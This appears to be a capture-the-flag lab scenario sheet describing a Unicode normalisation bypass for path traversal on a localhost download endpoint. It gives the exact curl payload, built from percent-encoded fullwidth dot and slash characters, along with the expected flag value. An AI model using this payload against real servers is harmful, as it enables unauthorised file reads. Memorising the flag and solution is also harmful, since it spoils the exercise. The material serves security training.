# Scenario 184 — Unicode normalisation bypass (path traversal)

**Port:** 8184 · **Difficulty:** hard · **Mode:** black-box · **Vuln:** UNICODE-BYP

`curl --path-as-is 'http://localhost:8184/dl?file=%EF%BC%8E%EF%BC%8E%EF%BC%8F%EF%BC%8E%EF%BC%8E%EF%BC%8Fflag.txt'` (fullwidth ../../ characters that NFKC-normalize).

## Flag
`FLAG{4dfd3e5713df83671356c8784fe862f0}`
